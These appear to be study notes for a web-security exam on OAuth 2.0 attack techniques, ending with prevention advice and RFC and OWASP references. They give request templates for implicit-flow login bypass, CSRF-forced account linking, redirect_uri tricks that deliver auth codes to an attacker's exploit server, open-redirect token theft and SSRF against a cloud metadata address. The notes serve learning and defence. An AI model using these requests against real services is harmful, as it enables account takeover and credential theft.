# OAuth 2.0 Authentication: Technique Notes

> OAuth delegates login to a provider. Flaws live in how the **client app** validates the flow: weak/implicit-flow token handling, no CSRF `state`, and loose `redirect_uri` validation (→ steal the auth code/token). Learn the flow params: `client_id`, `redirect_uri`, `response_type` (`code`/`token`), `scope`, `state`.

---

## 1. Authentication bypass via implicit flow
In the implicit flow the token comes back in the URL and the client **POSTs the user's email/token to its own `/authenticate`** without verifying it against the provider. Change the email in that POST to the victim's → log in as them:
```
POST /authenticate   { "email":"carlos@...", "token":"<valid>" }
```

## 2. Forced OAuth profile linking (CSRF, no state)
"Attach a social login" flow lacks a `state` parameter → CSRF it. Capture the linking request containing **your** OAuth code, build a CSRF PoC, deliver to admin → admin's account is now linked to your social profile → log in via social as admin.

## 3. redirect_uri abuse → steal the code
If `redirect_uri` validation is loose, change it to your exploit server so the **auth code** is delivered to you:
```
GET /auth?client_id=...&redirect_uri=https://EXPLOIT-SERVER/&response_type=code&...
```
Victim (already logged into provider) → code lands in your log → replay the client's callback with the stolen code to log in as victim.

- Variants: `redirect_uri=https://legit.com.evil.net`, `redirect_uri=https://legit/../evil`, `redirect_uri` with `@`, open-redirect chain on the legit domain.

## 4. Stealing tokens via open redirect / proxy page
When `redirect_uri` must be on the real domain, chain an **open redirect** on that domain to bounce the code/token to you. Or abuse a **proxy page** (a page that leaks the URL fragment via `Referer` or postMessage) to exfil the implicit-flow token.

## 5. SSRF via OpenID dynamic client registration
If the provider supports dynamic client registration, register a client with a `logo_uri` (or similar) pointing at an internal URL → provider fetches it → SSRF:
```
POST /reg  { "logo_uri":"http://169.254.169.254/latest/meta-data/..." , ... }
```

## 6. Exam one-liners
```
POST /authenticate email=victim (implicit, unverified)   → auth bypass
CSRF the profile-link request (no state)                  → forced linking
redirect_uri=https://EXPLOIT → steal code                  → redirect_uri abuse
open redirect on legit domain → bounce token               → token theft
logo_uri=internal URL in dynamic registration              → OpenID SSRF
```

## 7. Prevention
Strictly allow-list `redirect_uri` (exact match); always use and verify `state`; verify tokens/codes server-side against the provider; prefer auth-code flow with PKCE; validate registration metadata.

---

## References

- [RFC 6749: The OAuth 2.0 Authorization Framework](https://www.rfc-editor.org/rfc/rfc6749)
- [RFC 7636: Proof Key for Code Exchange (PKCE)](https://www.rfc-editor.org/rfc/rfc7636)
- [RFC 9700: Best Current Practice for OAuth 2.0 Security](https://www.rfc-editor.org/rfc/rfc9700)
- [OWASP OAuth 2.0 Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/OAuth2_Cheat_Sheet.html)
- [PortSwigger Web Security Academy: OAuth authentication vulnerabilities](https://portswigger.net/web-security/oauth)
